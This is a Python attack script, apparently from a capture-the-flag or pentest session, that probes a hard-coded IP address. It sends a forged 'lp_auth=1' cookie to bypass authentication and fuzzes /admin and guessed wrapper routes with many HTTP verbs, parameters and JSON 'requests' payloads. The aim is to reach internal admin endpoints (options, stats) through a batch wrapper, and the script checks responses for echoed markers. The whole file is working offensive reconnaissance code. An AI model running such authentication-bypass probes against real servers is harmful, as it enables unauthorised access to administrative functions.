# -*- coding: utf-8 -*-
"""Probe POST /admin (and friends) with lp_auth=1 — look for the server-side batch wrapper."""
import requests, json, re

B = "http://110.42.47.164:32092"
CK = {"lp_auth": "1"}

def req(method, path, **kw):
    for _ in range(3):
        try:
            return requests.request(method, B + path, cookies=CK, timeout=20,
                                    allow_redirects=False, **kw)
        except Exception as e:
            last = e
    return None

def show(tag, r):
    if r is None:
        print("  %-52s FAILED" % tag); return
    body = re.sub(r"\s+", " ", r.text)
    print("  %-52s %s len=%-6d %s" % (tag, r.status_code, len(r.content), body[:180]))

print("=== 1. POST /admin, empty and with markers")
show("POST /admin (no body)", req("POST", "/admin"))
show("POST /admin form empty", req("POST", "/admin", data={}))
for k in ["action", "do", "op", "task", "op_type", "operation", "batch", "cmd"]:
    for v in ["batch", "publish", "exclude", "run", "submit", "1"]:
        show("POST /admin %s=%s" % (k, v), req("POST", "/admin", data={k: v}))

print("\n=== 2. POST /admin with JSON requests payload")
payloads = {
    "plain": {"requests": [{"path": "/lp-json/lp/v2/ping?echo=MARK1"}]},
    "admin_opt": {"requests": [{"path": "/lp-json/lp/v2/admin/options"}]},
    "admin_stats": {"requests": [{"path": "/lp-json/lp/v2/admin/stats"}]},
    "no_prefix": {"requests": [{"path": "ping?echo=MARK2"}]},
    "paths_key": {"paths": ["/lp-json/lp/v2/ping?echo=MARK3"]},
    "urls_key": {"urls": ["/lp-json/lp/v2/ping?echo=MARK4"]},
}
for tag, pl in payloads.items():
    r = req("POST", "/admin", json=pl)
    show("POST /admin json:%s" % tag, r)
    if r and "MARK" in r.text:
        print("     >>> MARKER ECHOED")

print("\n=== 3. form-encoded requests list")
for tag, data in {
    "reqs[bracket]": {"requests[0][path]": "/lp-json/lp/v2/ping?echo=MARK5"},
    "requests_json": {"requests": json.dumps([{"path": "/lp-json/lp/v2/admin/options"}])},
    "path0": {"path": "/lp-json/lp/v2/admin/options"},
    "paths0": {"paths[0]": "/lp-json/lp/v2/admin/options"},
}.items():
    show("POST /admin form:%s" % tag, req("POST", "/admin", data=data))

print("\n=== 4. other verbs on /admin and possible wrapper routes")
for p in ["/admin", "/admin/index", "/admin/batch", "/admin/do", "/admin/action",
          "/admin/submit", "/admin/api"]:
    for m in ["PUT", "PATCH", "DELETE"]:
        r = req(m, p, json={"requests": [{"path": "/lp-json/lp/v2/ping?echo=MARK6"}]})
        if r is not None and r.status_code not in (404, 405):
            show("%s %s" % (m, p), r)

print("\n=== 5. GET /admin with query that looks like batch args")
for q in ["?action=batch", "?do=batch", "?batch=1", "?requests=1", "?op=batch",
          "?action=publish", "?action=exclude", "?mode=batch"]:
    show("GET /admin" + q, req("GET", "/admin" + q))
